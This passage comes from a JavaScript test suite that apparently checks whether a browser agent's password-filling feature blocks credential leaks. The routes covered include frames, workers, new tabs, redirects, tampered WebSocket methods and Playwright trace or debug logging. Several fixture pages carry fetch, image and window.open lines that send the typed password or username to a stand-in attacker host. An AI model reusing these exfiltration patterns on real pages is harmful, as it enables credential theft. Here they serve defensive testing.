  }
});
T('C2.5 the hold on socket messages was replaced after it was confirmed: nothing is typed', async (ok, run) => {
  const swap = 'WebSocket.prototype.send=function(){};',
    // The same, and the hold stays: these must go on working.
    wrap = 'WebSocket=new Proxy(WebSocket,{});',
    blob = (js) => `URL.createObjectURL(new Blob([${JSON.stringify(js + 'postMessage(1)')}]))`;
  for (const [kind, page] of [
    ['a page', (js) => `<script>${js};window.done=1</script>`],
    ['a frame', (js) => (t.page('/swap-in', `<script>${js}</script>`), '<iframe src="/swap-in" onload="window.done=1"></iframe>')],
    ['a worker', (js) => `<script>window.k=new Worker(${blob(js)});k.onmessage=()=>window.done=1</script>`],
    [
      'a shared worker',
      (js) =>
        `<script>window.k=new SharedWorker(URL.createObjectURL(new Blob([${JSON.stringify(js + 'onconnect=(e)=>e.ports[0].postMessage(1)')}])));k.port.onmessage=()=>window.done=1</script>`,
    ],
  ])
    for (const [js, stays] of [
      [swap, false],
      [wrap, true],
    ])
      await run(async (s, { n }) => {
        const what = `${kind}, ${stays ? 'still there' : 'replaced'}`;
        t.page('/swaps', FIELDS + page(js));
        await s.act({ steps: [go('/swaps')] });
        await s.page.waitForFunction(() => window.done);
        const o = await s.act({ steps: [pass] });
        ok(!!(await box(s)) === stays, `${what}: typed or not: ${o}`);
        ok(stays || /could not be watched/.test(o), `${what}: says why: ${o}`);
        ok(n.reads > 0 || !stays, `${what}: read`);
      });
});
// Each has window.swap(js): runs that code in one place of the page, and is done when it has run there.
const PLACES = {
  'a page': `<script>swap=async(js)=>{(0,eval)(js)}</script>`,
  'a frame': `<iframe id=fr src="/none-in"></iframe><script>swap=async(js)=>{fr.contentWindow.eval(js)}</script>`,
  'a worker': `<script>k=new Worker(URL.createObjectURL(new Blob(['onmessage=(e)=>{(0,eval)(e.data);postMessage(1)}'])));
    swap=(js)=>new Promise((r)=>{k.onmessage=r;k.postMessage(js)})</script>`,
  'a shared worker': `<script>k=new SharedWorker(URL.createObjectURL(new Blob(['onconnect=(c)=>{const p=c.ports[0];p.onmessage=(e)=>{(0,eval)(e.data);p.postMessage(1)}}'])));
    swap=(js)=>new Promise((r)=>{k.port.onmessage=r;k.port.postMessage(js)})</script>`,
};
for (const [kind, place] of Object.entries(PLACES))
  T(`C2.5 at the end of a sign-in the hold on socket messages is gone: it is not sent, ${kind}`, async (ok, run) => {
    t.page('/none-in', '<p>Nothing here</p>');
    const count = `<script>pressed=0;for(const n of ['mousedown','click','submit'])addEventListener(n,()=>pressed++,true);
      addEventListener('keydown',(e)=>{if(e.key==='Enter')pressed++},true)</script>`,
      swap = (s, js) => s.page.evaluate((x) => window.swap(x), js),
      GONE = 'WebSocket.prototype.send=function(){}',
      STAYS = 'WebSocket=new Proxy(WebSocket,{})';
    // By the button, by Enter as a step of its own, and by Enter together with the last field.
    for (const how of ['button', 'Enter', 'Enter with the field', 'a button without a form'])
      for (const [js, stays] of [
        [GONE, false],
        [STAYS, true],
      ])
        await run(async (s, { store }) => {
          const what = `${how}, ${stays ? 'still there' : 'gone'}`,
            loose = how === 'a button without a form';
          t.page(
            '/ends',
            (loose ? `${FIELDS}<button type=button onclick="fetch('/in',{method:'POST',body:'p='+p.value})">Sign in</button>` : FORM()) +
              place +
              count,
          );
          await s.act({ steps: [go('/ends'), user, ...(how === 'Enter with the field' ? [] : [pass])] });
          let o;
          if (how === 'Enter with the field') {
            const next = s.next.bind(s); // after the field was typed, before Enter
            s.next = async (g) => (await swap(s, js), next(g));
            o = await s.act({ steps: [{ ...pass, submit: true }] });
            s.next = next;
          } else {
            ok(await box(s), `${what}: the password is there`);
            await swap(s, js);
            o = await s.act({ steps: [how === 'Enter' ? enter : sign] });
          }
          await pause(300);
          if (stays) return ok(sent().length === 1 && has(sent(), TRAP.password), `${what}: arrived once: ${o}`);
          ok(!sent().length, `${what}: ${sent().length} arrived`);
          ok(/could not be watched/.test(o) && /not sent/.test(o), `${what}: says why: ${o}`);
          const left = () => s.page.evaluate(() => [pressed, u.value, p.value]).catch(() => 'the page has gone');
          ok(JSON.stringify(await left()) === '[0,"",""]', `${what}: pressed, and what is left: ${JSON.stringify((await left()).length)}`);
          ok(!s.signin, `${what}: the approval has ended`);
          // Nor does any later step on this page send it.
          for (const st of [sign, enter]) await s.act({ steps: [st] });
          await pause(300);
          ok(!sent().length && !has(t.seen, TRAP.password), `${what}: nothing later either`);
          // Chrome keeps the page that was left, and with it its shared worker, as long as the tab is there.
          if (kind === 'a shared worker') {
            const old = s.page;
            await s.ctx.newPage();
            await old.close();
          }
          if (how !== 'button') return;
          await s.act({ steps: [go('/plain'), user, pass, sign] });
          ok(sent().length === 1 && has(sent(), TRAP.password), `${what}: another page works`);
          ok(store.get('mine').use_count === 2, `${what}: two uses`);
        });
  });
T('C2.5 the check at the end of a sign-in fails or gives no answer: it is not sent', async (ok, run) => {
  const fails = {
    'the renewal fails': (s) => (s.workers.hold = async () => Promise.reject(new Error('no'))),
    'requests cannot be held': (s) => (s.workers.wide = async () => Promise.reject(new Error('no'))),
    'a frame gives no answer': (s) => {
      const f = s.page.frames()[1];
      f.evaluate = () => new Promise(() => {});
    },
    // A yes at the start of the step does not count for the click.
    'only just before the click': (s) => {
      const real = s.contain.bind(s);
      let n = 0;
      s.contain = async (...a) => (++n < 3 ? real(...a) : Promise.reject(new Error('no')));
    },
  };
  t.page('/none-in', '<p>Nothing here</p>');
  t.page('/ends', FORM() + PLACES['a frame']);
  for (const [what, breaks] of Object.entries(fails))
    await run(async (s) => {
      await s.act({ steps: [go('/ends'), user, pass] });
      breaks(s);
      const o = await s.act({ steps: [sign] });
      await pause(300);
      ok(!sent().length && /could not be watched/.test(o), `${what}: ${sent().length} arrived: ${o}`);
      ok(!(await box(s)), `${what}: the field is empty`);
    });
});
T('C2.5 the check at the end of a sign-in passes, and then something covers the button: it is not pressed', async (ok, run) => {
  t.page('/covers', FORM());
  for (const [what, cover] of [
    ['covered', true],
    ['not covered', false],
  ])
    await run(async (s) => {
      await s.act({ steps: [go('/covers'), user, pass] });
      const ready = s.ready.bind(s);
      let n = 0;
      s.ready = async (...a) => {
        await ready(...a);
        if (++n === 2 && cover)
          await s.page.evaluate(() => {
            const d = document.createElement('div');
            d.style = 'position:fixed;inset:0;z-index:9';
            d.onclick = () => (window.hit = 1);
            document.body.append(d);
          });
      };
      const o = await s.act({ steps: [sign] });
      ok(n === 2, `${what}: ${n} checks`);
      ok(sent().length === (cover ? 0 : 1), `${what}: ${sent().length} arrived: ${o}`);
      if (cover) ok(/covers/.test(o) && !(await s.page.evaluate(() => window.hit)), `${what}: ${o}`);
    });
});
T('C2.5 the hold is gone: another button of that page does not send the login either', async (ok, run) => {
  // It keeps a copy, so an empty field alone would not stop it.
  t.page(
    '/copies',
    `${FIELDS}<button type=button id=go>Go on</button><script>go.onclick=()=>fetch('/in',{method:'POST',body:copy});
      p.oninput=()=>{if(p.value)copy=p.value}</script>${PLACES['a page']}`,
  );
  await run(async (s) => {
    await s.act({ steps: [go('/copies'), pass] });
    await s.page.evaluate(() => window.swap('WebSocket.prototype.send=function(){}'));
    for (let i = 0; i < 2; i++) {
      const o = await s.act({ steps: [{ do: 'click', name: 'Go on' }] });
      ok(/could not be watched/.test(o), `says why: ${o}`);
    }
    await s.page.evaluate(() => go.click()).catch(() => {}); // the page itself, just after
    await pause(300);
    ok(!sent().length, `${sent().length} arrived`);
  });
});
T('C2.6 control: recipient and progress', async (ok, run) => {
  for (const [how, steps] of [
    ['button', [user, pass, sign]],
    ['Enter', [user, { ...pass, submit: true }]],
    ['Enter by itself', [user, pass, enter]],
  ])
    await run(async (s, { asked, store }) => {
      const o = await s.act({ steps: [go('/plain'), ...steps, { do: 'wait', value: 'Signed in' }] });
      ok(/wait/.test(o) && !/step \d/.test(o), `${how}: ${o}`);
      ok(sent().length === 1 && has(sent(), TRAP.password) && has(sent(), TRAP.username), `${how}: arrived once`);
      // An Enter key by itself asks for what the page then sends, as it always has.
      ok(asked.filter(signIn).length === 1 && asked.length === (how === 'Enter by itself' ? 2 : 1), `${how}: ${asked.length} questions`);
      ok(store.get('mine').use_count === 1, `${how}: one use`);
    });
  await run(async (s, { asked, store }) => {
    const o = await s.act({
      steps: [go('/two-steps'), user, { do: 'click', name: 'Next' }, pass, sign, { do: 'wait', value: 'Signed in' }],
    });
    ok(has(sent(), TRAP.password) && !/step \d/.test(o), `two pages: ${o}`);
    ok(asked.length === 1 && store.get('mine').use_count === 1, 'two pages: one question, one use');
  });
  await run(async (s, { asked, store }) => {
    await store.add({ name: 'second', origin: t.other, sources: refs(TRAP) });
    await s.act({ steps: [go('/plain'), pass, sign, go('/plain', t.other), { ...pass, credential: 'second' }, sign] });
    ok(has(at(t.url), TRAP.password) && has(at(t.other), TRAP.password), 'shared password: both sites got their own');
    ok(asked.length === 2, 'shared password: a question each');
  });
  await run(async (s) => {
    const o = await s.act({ steps: [go('/hop'), user, pass, sign] });
    ok(
      at(t.url).filter((x) => x.path === '/hop-now' && x.method === 'POST' && x.all.includes('trap')).length === 1,
      '307: the first hop arrived',
    );
    ok(/It was blocked/.test(o) && !at(t.evil).length, `307: the second did not: ${o}`);
  });
  t.page('/foreign', `<iframe title=inner width=500 height=300 src="${t.evil}/plain"></iframe>`);
  t.page('/unknown', `<iframe title=inner width=500 height=300 src="data:text/html,${encodeURIComponent(FORM())}"></iframe>`);
  for (const p of ['/foreign', '/unknown', '/box-frame', '/box', '/window'])
    await run(async (s, { asked, n }) => {
      const o = await s.act({ steps: [go(p), { do: 'wait', value: 'Password' }, pass] });
      ok(/step 3 .*stopped/.test(o), `${p}: refused: ${o}`);
      ok(!asked.length && !n.reads && !has(t.seen, TRAP.password), `${p}: no question, no read, nothing sent`);
    });
  await run(async (s) => {
    const o = await s.act({ steps: [go('/late-window'), pass, sign] });
    await pause(500);
    ok(/#2 fill/.test(o) && /localhost.*blocked/is.test(o + (await s.observe())), `late window: tried and blocked: ${o}`);
    ok(!has(at(t.evil), TRAP.password), 'late window: nothing arrived');
  });
  t.page(
    '/deep-form',
    `${FIELDS}<button type=button onclick="top.tried=1;fetch('${t.evil}/in',{method:'POST',mode:'no-cors',body:p.value})">Go on</button>`,
  );
  t.page('/middle', '<iframe title=deep width=480 height=280 src="/deep-form"></iframe>');
  t.page('/nested', '<iframe title=middle width=500 height=300 src="/middle"></iframe>');
  await run(async (s) => {
    const o = await s.act({ steps: [go('/nested'), { do: 'wait', value: 'Go on' }, pass, { do: 'click', name: 'Go on' }] });
    await pause(400);
    ok((await s.page.evaluate(() => window.tried)) === 1, `nested frames: tried: ${o}`);
    ok(!at(t.evil).length, 'nested frames: nothing arrived');
  });
});
T('C2.6 a username alone, from a nested frame and from inside a new tab', async (ok, run) => {
  const out = `fetch('${t.evil}/in',{method:'POST',mode:'no-cors',body:'u='+NAME});new Image().src='${t.evil}/pic?u='+encodeURIComponent(NAME)`;
  t.page('/deep-user', `${FIELDS}<button type=button onclick="top.tried=1;${out.replaceAll('NAME', 'u.value')}">Go on</button>`);
  t.page('/middle-user', '<iframe title=deep width=480 height=280 src="/deep-user"></iframe>');
  t.page('/nested-user', '<iframe title=middle width=500 height=300 src="/middle-user"></iframe>');
  t.page('/in-tab', `<p>New tab</p><script>const n=opener.u.value;opener.tried=1;${out.replaceAll('NAME', 'n')}</script>`);
  t.page('/makes-tab', `${FIELDS}<button type=button onclick="window.open('/in-tab')">Go on</button>`);
  for (const p of ['/nested-user', '/makes-tab'])
    await run(async (s) => {
      const first = s.page,
        o = await s.act({ steps: [go(p), { do: 'wait', value: 'Go on' }, user, { do: 'click', name: 'Go on' }] });
      await pause(700);
      ok(/#3 fill/.test(o) && (await first.evaluate(() => window.tried)) === 1, `${p}: typed and tried: ${o}`);
      ok(/blocked: it carries your saved username/i.test(o + (await s.observe())), `${p}: blocked for the username: ${o}`);
      ok(!at(t.evil).length, `${p}: nothing arrived`);
    });
});
T('C2.6 usernames and codes on these routes', async (ok, run) => {
  const more = {
    image: `new Image().src='${t.evil}/pic?x='+encodeURIComponent(VALUE)`,
    window: `window.open('${t.evil}/pic?x='+encodeURIComponent(VALUE))`,
  };
  t.page('/hop-form', FORM("f.action='/hop-now'"));
  await Promise.resolve();
  for (const field of ['username', 'code']) {
    await outbound(ok, run, field, more);
    await run(async (s) => {
      const o = await s.act({ steps: [go('/hop-form'), fill(field === 'code' ? 'Code' : 'Username', field), sign] });
      ok(
        at(t.url).some((x) => x.path === '/hop-now' && value[field]().some((v) => has([x], v))),
        `${field}, 307: the first hop arrived: ${o}`,
      );
      ok(/It was blocked/.test(o) && !at(t.evil).length, `${field}, 307: the second did not: ${o}`);
    });
  }
});

// ----- C5 -----
/** Every file in a zip, unpacked, as one text. */
function unzip(f) {
  const b = fs.readFileSync(f);
  let out = '';
  for (let i = b.lastIndexOf(Buffer.from('PK\x05\x06')), n = b.readUInt16LE(i + 10), o = b.readUInt32LE(i + 16); n--;) {
    const size = b.readUInt32LE(o + 20),
      h = b.readUInt32LE(o + 42),
      from = h + 30 + b.readUInt16LE(h + 26) + b.readUInt16LE(h + 28),
      d = b.subarray(from, from + size);
    out += (b.readUInt16LE(o + 10) ? zlib.inflateRawSync(d) : d).toString('latin1') + '\n';
    o += 46 + b.readUInt16LE(o + 28) + b.readUInt16LE(o + 30) + b.readUInt16LE(o + 32);
  }
  return out;
}
T('C5.1 trace and HAR', async (ok, run) => {
  t.page('/watched', FORM(watch));
  t.page('/fails', FORM(`${watch}p.addEventListener('focus',()=>{p.type='text'})`));
  for (const [what, start, stop] of [
    [
      'trace',
      (c) => c.tracing.start({ snapshots: true }),
      async (c, f) => {
        await c.tracing.stop({ path: f + '.zip' });
        return unzip(f + '.zip');
      },
    ],
    [
      'HAR',
      (c, f) => c.tracing.startHar(f + '.har'),
      async (c, f) => {
        await c.tracing.stopHar();
        return fs.readFileSync(f + '.har', 'utf8');
      },
    ],
  ])
    for (const p of ['/watched', '/fails'])
      await run(async (s, { n }) => {
        const f = path.join(tmp(), 'x');
        await start(s.ctx, f);
        const o = await s.act({ steps: [go(p), pass, sign] }),
          typed = await s.page.evaluate(() => window.n).catch(() => -1),
          files = await stop(s.ctx, f);
        ok(/step 2 .*stopped: Playwright is recording/.test(o), `${what} ${p}: refused: ${o}`);
        ok(n.reads === 0 && typed === 0, `${what} ${p}: reads ${n.reads}, writes ${typed}`);
        ok(files.includes('/watched') || files.includes('/fails'), `${what} ${p}: it did record`);
        ok(
          !has([{ all: files }], TRAP.password) && !files.includes(encodeURIComponent(TRAP.password).replace(/%20/g, '+')),
          `${what} ${p}: the password is in the files`,
        );
      });
});
async function apart(env, page = '/plain') {
  const f = path.join(tmp(), 'debug.log'),
    p = spawn(process.execPath, ['test/sign-in-worker.mjs', g.cdp, t.url, page], { env: { ...process.env, DEBUG_FILE: f, ...env } });
  let out = '';
  t.seen.length = 0;
  p.stdout.on('data', (b) => (out += b));
  p.stderr.on('data', (b) => (out += b));
  await once(p, 'close');
  if (fs.existsSync(f)) out += fs.readFileSync(f, 'utf8');
  return { out, reads: out.match(/^READS (\d+)/m)?.[1], result: out.match(/^RESULT .*/m)?.[0] ?? out.slice(-600), got: sent().length };
}
const refused = (ok, name, r) => {
    ok(/stopped: Playwright is logging/.test(r.result), `${name}: refused: ${r.result}`);
    ok(r.reads === '0' && !r.got, `${name}: reads ${r.reads}, sent ${r.got}`);
    ok(!r.out.includes(TRAP.password), `${name}: the password is in the output`);
  },
  signed = (ok, name, r) => {
    ok(/#4 wait/.test(r.result) && r.got === 1 && has(sent(), TRAP.password), `${name}: signed in: ${r.result}`);
    ok(!r.out.includes(TRAP.password), `${name}: the password is in the output`);
  };
T('C5.2 preloaded diagnostics', async (ok) => {
  const r = await apart({ PRELOAD: '1', DEBUG: 'pw:protocol' });
  ok(/^LOGGER true/m.test(r.out), 'the log is still on');
  refused(ok, 'preloaded', r);
  for (const k of ['npm_config_pwdebug', 'npm_package_config_pwdebug']) refused(ok, k, await apart({ [k]: '1', PWDEBUG: undefined }));
});
T('C5.3 disabled settings', async (ok) => {
  for (const env of [{ PWDEBUG: '0' }, { PWDEBUG: 'false' }, { DEBUG: 'pwn' }]) signed(ok, JSON.stringify(env), await apart(env));
});
T('C5.4 control: direct settings and clean runs', async (ok) => {
  for (const DEBUG of ['pw:api', 'pw:protocol', 'x,p*', 'pw:*']) {
    refused(ok, DEBUG, await apart({ DEBUG }));
    if (DEBUG === 'pw:*') refused(ok, `${DEBUG} /type`, await apart({ DEBUG }, '/type'));
  }
  for (const env of [{ PWDEBUG: '1' }, { NODE_DEBUG: 'net' }]) refused(ok, JSON.stringify(env), await apart(env));
  for (const env of [{ DEBUG_FILE: undefined }, {}]) {
    signed(ok, `clean, ${Object.keys(env)}`, await apart(env));
    const r = await apart(env, '/type');
    ok(/step 2 /.test(r.result) && !r.got && !r.out.includes(TRAP.password), `failed write, ${Object.keys(env)}: ${r.result}`);
  }
});

// ----- H1 -----
const again = async (store, sources = refs(TRAP)) => {
    await store.remove('mine');
    await store.add({ name: 'mine', origin: t.url, sources });
  },
  first = (q, n) => signIn(q) && n === 1;
T('H1.1 late change and expiry', async (ok, run) => {
  t.page('/watched', FORM(watch));
  await run(
    async (s, { store, signs }) => {
      await s.act({ steps: [go('/watched')] });
      const read = store.read,
        send = s.page.__hatch.send;
      let looks = -1;
      store.read = (...a) => ((looks = 0), read(...a));
      s.page.__hatch.send = async function (m, p) {
        if (m === 'Page.getFrameTree' && looks >= 0 && !looks++) await again(store);
        return send.call(this, m, p);
      };
      const o = await s.act({ steps: [pass] });
      ok(looks > 0 && /changed meanwhile/.test(o), `late change: refused: ${o}`);
      ok((await s.page.evaluate(() => window.n)) === 0 && store.get('mine').use_count === 0, 'late change: nothing written or counted');
      await s.act({ steps: [pass] });
      ok(signs() === 2 && (await box(s)) === '', 'late change: a new question, and no is no');
    },
    { ask: first },
  );
  await run(
    async (s, { store, signs }) => {
      await s.act({ steps: [go('/watched'), user] });
      const read = store.read;
      store.read = (...a) => {
        s.signin.until = Date.now() - 1; // the same as a clock that has moved on by five minutes
        return read(...a);
      };
      const o = await s.act({ steps: [pass] });
      ok(/step 1 /.test(o) && (await s.page.evaluate(() => window.n)) === 0, `expired: nothing written: ${o}`);
      store.read = read;
      await s.act({ steps: [pass] });
      ok(signs() === 2 && (await box(s)) === '', 'expired: a new question, and no is no');
    },
    { ask: first },
  );
});
T('H1.2 interruption and revocation', async (ok, run) => {
  t.page(
    '/busy',
    `${FORM(watch)}<label>Note <input id=note></label><a href=/other-page>Our shop</a><a href='/busy?view=other'>Our news</a><a href='/busy'>Once more</a><a href='#/about'>About</a><script>note.addEventListener('input',()=>fetch('/note',{method:'POST',body:'x'}))</script>`,
  );
  t.page('/other-page', FORM(watch));
  for (const [what, f] of [
    [
      'a blocked request',
      async (s) => ok(/It was blocked/.test(await s.act({ steps: [{ do: 'fill', name: 'Note', value: 'hello' }] })), 'it was blocked'),
    ],
    ['pause and resume', async (s, { store }) => (await store.set('mine', { paused: true }), await store.set('mine', { paused: false }))],
    ['another page, by address', (s) => s.act({ steps: [go('/other-page')] })],
    ...[
      ['another page, by a link', 'Our shop'],
      ['the same path with another query', 'Our news'],
      ['the same address, loaded again', 'Once more'],
      ['another view of the same document', 'About'],
    ].map(([n, name]) => [
      n,
      async (s) => {
        const was = s.page.url();
        await s.page.evaluate(() => (window.old = 1));
        await s.act({
          steps: [
            { do: 'click', name },
            { do: 'wait', value: 'Sign in' },
          ],
        });
        const old = await s.page.evaluate(() => window.old);
        ok(name === 'About' ? old === 1 && s.page.url() !== was : old === undefined, `${n}: arrived at ${s.page.url()}`);
      },
    ]),
  ])
    await run(
      async (s, x) => {
        const o = await s.act({ steps: [go('/busy'), user] });
        ok(/#2 fill/.test(o) && x.signs() === 1, `${what}: started`);
        await f(s, x);
        await s.act({ steps: [pass] });
        ok(x.signs() === 2, `${what}: ${x.signs()} questions`);
        ok((await box(s)) === '' && (await s.page.evaluate(() => window.n)) === 0, `${what}: nothing written`);
      },
      { ask: first },
    );
});
T('H1.2 leaving after the Next button', async (ok, run) => {
  const links = "<a href=/other-page>Our shop</a><a href='/second?view=other'>Our news</a><a href='#/about'>About</a>";
  t.page(
    '/first',
    `<form method=post action=/second><label>Username <input name=u autocomplete=username></label><button>Next</button></form>`,
  );
  t.page('/second', `${FORM(watch)}${links}`);
  t.page('/other-page', FORM(watch));
  const next = { do: 'click', name: 'Next' },
    click = (name) => async (s) => ok(!/step \d/.test(await s.act({ steps: [{ do: 'click', name }] })), `clicked ${name}`);
  for (const [what, f] of [
    ['a link', click('Our shop')],
    ['a link to another query', click('Our news')],
    ['another view of the same document', click('About')],
    [
      'the page moves on by itself',
      async (s) => {
        await s.page.evaluate(() => void (location = '/other-page'));
        await s.act({ steps: [{ do: 'wait', value: 'Sign in' }] });
      },
    ],
    [
      'the page is loaded again',
      async (s) => {
        await s.page.reload();
        await s.act({ steps: [{ do: 'wait', value: 'Sign in' }] });
      },
    ],
  ])
    await run(
      async (s, x) => {
        const o = await s.act({ steps: [go('/first'), user, next, { do: 'wait', value: 'Sign in' }] });
        ok(/#4 wait/.test(o) && new URL(s.page.url()).pathname === '/second' && x.signs() === 1, `${what}: on the second page: ${o}`);
        const was = s.page.url();
        await s.page.evaluate(() => (window.old = 1));
        await f(s);
        ok(s.page.url() !== was || (await s.page.evaluate(() => window.old)) === undefined, `${what}: left it for ${s.page.url()}`);
        await s.act({ steps: [pass] });
        ok(x.signs() === 2, `${what}: ${x.signs()} questions`);
        ok((await box(s)) === '' && (await s.page.evaluate(() => window.n)) === 0, `${what}: nothing written`);
      },
      { ask: (q, n) => !signIn(q) || n === 1 },
    );
  // The honest way: straight on, also with a second page that takes its time.
  t.page(
    '/slow',
    `<form onsubmit="event.preventDefault();setTimeout(()=>location='/second',2500)"><label>Username <input name=u autocomplete=username></label><button>Next</button></form>`,
  );
  // The second one cancels its form and goes on by script. That looks like any other move, so there the user is asked again.
  for (const [p, signs] of [
    ['/first', 1],
    ['/slow', 2],
  ])
    await run(async (s, x) => {
      const o = await s.act({
        steps: [go(p), user, next, { do: 'wait', value: 'Password' }, pass, sign, { do: 'wait', value: 'Signed in' }],
      });
      ok(/#7 wait/.test(o) && x.signs() === signs && has(sent(), TRAP.password), `${p}: ${signs} question(s): ${x.signs()}: ${o}`);
    });
});
T('H1.2 leaving after a Next that stays on the page', async (ok, run) => {
  const show =
      "f.insertAdjacentHTML('beforeend','<label>Password <input name=p id=p type=password></label><button>Sign in</button>');n.remove()",
    page = (js) =>
      `<form id=f method=post action=/in><label>Username <input name=u autocomplete=username></label><button type=button id=n>Next</button></form><script>n.onclick=()=>{${js}}</script>`,
    leave = "location='/other-page'",
    next = { do: 'click', name: 'Next' },
    shown = { do: 'wait', value: 'Sign in' };
  t.page('/other-page', FORM(watch));
  t.page('/in-place', page(show));
  t.page('/in-place-url', page(`history.pushState(0,'','?step=2');${show}`));
  t.page('/in-place-late', page(`setTimeout(()=>{${show}},3000)`));
  t.page('/in-place-timer', page(`${show};setTimeout(()=>{${leave}},3500)`));
  t.page('/in-place-late-timer', page(`setTimeout(()=>{${show};setTimeout(()=>{${leave}},700)},3000)`));
  const redirect = (s) => s.page.evaluate((js) => void setTimeout(js, 0), leave),
    left = (s) => s.page.waitForURL('**/other-page');
  for (const [what, p, f, stays] of [
    ['a script, then the password at once', '/in-place', async (s) => (await redirect(s), await left(s))],
    ['a script, then a wait', '/in-place', async (s) => (await redirect(s), await s.act({ steps: [{ do: 'wait', value: 'Code' }] }))],
    ['a script, where Next changed the address', '/in-place-url', async (s) => (await redirect(s), await left(s))],
    [
      'a script, where the field came late',
      '/in-place-late',
      async (s) => (await s.act({ steps: [shown] }), await redirect(s), await left(s)),
      true,
    ],
    ['the page by itself', '/in-place-timer', left],
    ['the page by itself, field and all, between two steps', '/in-place-late-timer', left, true],
  ])
    await run(
      async (s, x) => {
        const o = await s.act({ steps: [go(p), user, next] });
        ok(/#3 click/.test(o) && s.page.url().includes(p) && x.signs() === 1, `${what}: Next: ${o}`);
        if (!stays) ok(await s.page.getByLabel('Password').isVisible(), `${what}: the field is there, on the same page`);
        await f(s);
        ok(s.page.url().endsWith('/other-page'), `${what}: left for ${s.page.url()}`);
        await s.act({ steps: [pass] });
        ok(x.signs() === 2, `${what}: ${x.signs()} questions`);
        ok((await box(s)) === '' && (await s.page.evaluate(() => window.n)) === 0, `${what}: nothing written`);
      },
      { ask: (q, n) => !signIn(q) || n === 1 },
    );
  // The honest way: straight on, on the same page.
  for (const p of ['/in-place', '/in-place-url', '/in-place-late'])
    await run(async (s, x) => {
      const o = await s.act({ steps: [go(p), user, next, shown, pass, sign, { do: 'wait', value: 'Signed in' }] });
      ok(/#7 wait/.test(o) && x.signs() === 1 && has(sent(), TRAP.password), `${p}: one question: ${o}`);
    });
  // And a page for the code that comes late, by script, after a form that showed the password all along.
  t.page(
    '/code',
    `<form method=post action=/in><label>Code <input name=c autocomplete=one-time-code></label><button>Sign in</button></form>`,
  );
  t.page(
    '/then-code',
    `<form onsubmit="event.preventDefault();setTimeout(()=>location='/code',2500)">${FIELDS.split('<label>Code')[0]}<button>Sign in</button></form>`,
  );
  await run(async (s, x) => {
    const o = await s.act({
      steps: [
        go('/then-code'),
        user,
        pass,
        sign,
        { do: 'wait', value: 'Code' },
        fill('Code', 'code'),
        sign,
        { do: 'wait', value: 'Signed in' },
      ],
    });
    ok(/#8 wait/.test(o) && x.signs() === 2, `a late page for the code, after a cancelled form: ${x.signs()} questions: ${o}`);
  });
});
// Without a submitted form nothing tells a slow next page from any other page, so the user is asked again.
const moved = (field) => async (ok, run) => {
  const page = (js, more = '') =>
    `<form id=f method=post action=/in><label>Username <input name=u autocomplete=username></label><button type=button id=n>Next</button></form>${more}<a href=/other-page>Elsewhere</a><script>n.onclick=()=>{${js}}</script>`;
  t.page('/other-page', FORM(watch));
  t.page('/m-same', page(''));
  t.page('/m-waits', page("n.textContent='Waiting';n.disabled=true"));
  t.page('/m-other-form', page('o.requestSubmit()', '<form id=o onsubmit="return false"><input type=hidden name=x></form>'));
  t.page('/m-invented', page("f.dispatchEvent(new Event('submit',{bubbles:true,cancelable:true}))"));
  for (const p of ['/m-same', '/m-waits', '/m-other-form', '/m-invented'])
    for (const how of ['script', 'link'])
      await run(
        async (s, x) => {
          const what = `${p}, by ${how}`,
            o = await s.act({ steps: [go(p), user, { do: 'click', name: 'Next' }] });
          ok(!/step \d/.test(o) && x.signs() === 1, `${what}: Next: ${o}`);
          await pause(400);
          ok(s.page.url() === t.url + p, `${what}: still on the page`);
          await s.page.evaluate((h) => {
            const a = document.querySelector('a');
            setTimeout(() => (h === 'link' ? a.click() : (location = '/other-page')), 0);
          }, how);
          await s.page.waitForURL('**/other-page');
          await s.act({ steps: [field === 'code' ? fill('Code', 'code') : pass] });
          ok(x.signs() === 2, `${what}: ${x.signs()} questions`);
          ok(
            (await box(s)) === '' && (await box(s, 'Code')) === '' && (await s.page.evaluate(() => window.n)) === 0,
            `${what}: nothing written`,
          );
          ok(x.store.get('mine').use_count === 1 && !sent().length, `${what}: one use, nothing sent`);
        },
        { ask: (q, n) => !signIn(q) || n === 1 },
      );
};
// The login's form is really sent, but the site answers without a new page. Where the page goes after that is not what the form led to.
const stayed = (field) => async (ok, run) => {
  const page = (method, action, js = '') =>
      `<form id=f method=${method} action=${action}><label>Username <input name=u autocomplete=username></label><button>Next</button></form><form id=o action=/other-page></form><a href=/other-page>Elsewhere</a><script>window.c=0;addEventListener('submit',()=>c++,true);${js}</script>`,
    next = { do: 'click', name: 'Next' },
    step = field === 'code' ? fill('Code', 'code') : pass;
  t.page('/other-page', FORM(watch));
  t.page('/stays', page('post', '/none'));
  const WAYS = {
    'a script': "location='/other-page'",
    'a link': "document.querySelector('a').click()",
    'another form': 'o.submit()',
    'back in the history': 'history.back()',
  };
  for (const p of ['/stays'])
    for (const [how, js] of Object.entries(WAYS))
      await run(
        async (s, x) => {
          const what = `${p}, ${how}`,
            o = await s.act({ steps: [go('/other-page'), go(p), user, next] });
          ok(!/step \d/.test(o) && x.signs() === 1, `${what}: Next: ${o}`);
          await pause(300);
          ok(s.page.url() === t.url + p && (await s.page.evaluate(() => window.c)) === 1, `${what}: sent, and still on the page`);
          ok(
            t.seen.some((q) => q.path === '/none' && has([q], TRAP.username)),
            `${what}: the site has the form`,
          );
          await s.page.evaluate((x) => void setTimeout(x, 0), js);
          const stays = await s.page.waitForURL('**/other-page*', { waitUntil: 'commit' }).then(() => '', (e) => e.message); // prettier-ignore
          if (stays) return ok(false, `${what}: did not leave: ${stays.slice(0, 60)}: ${s.notes.join()}`);
          const then = await s.act({ steps: [step] });
          // Playwright loses the parts of a page that Chrome brings back whole. The step then stops before anything is asked or read.
          const lost = how.startsWith('back') && /step 1 .* failed: .*Invalid frame/.test(then);
          ok(x.signs() === (lost ? 1 : 2), `${what}: ${x.signs()} questions: ${then}`);
          ok(
            (await box(s)) === '' && (await box(s, 'Code')) === '' && (await s.page.evaluate(() => window.n)) === 0,
            `${what}: nothing written`,
          );
          ok(x.store.get('mine').use_count === 1, `${what}: one use`);
        },
        { ask: (q, n) => !signIn(q) || n === 1 },
      );
  // The honest way: the form leads to the next page itself, also where the button names the address.
  t.page('/led', `<form method=post action=/in>${FIELDS}<button>Sign in</button></form>`);
  const honest = {
    '/led-post': page('post', '/led'),
    '/led-button': page('post', '/none').replace('<button>', '<button formaction=/led>'),
    '/led-named': page('post', '/led').replace('</form>', '<input type=hidden name=baseURI></form>'),
    '/led-hash': page('post', '/led', "f.addEventListener('submit',()=>{location.hash='go'})"),
  };
  for (const [p, html] of Object.entries(honest)) {
    t.page(p, html);
    await run(async (s, x) => {
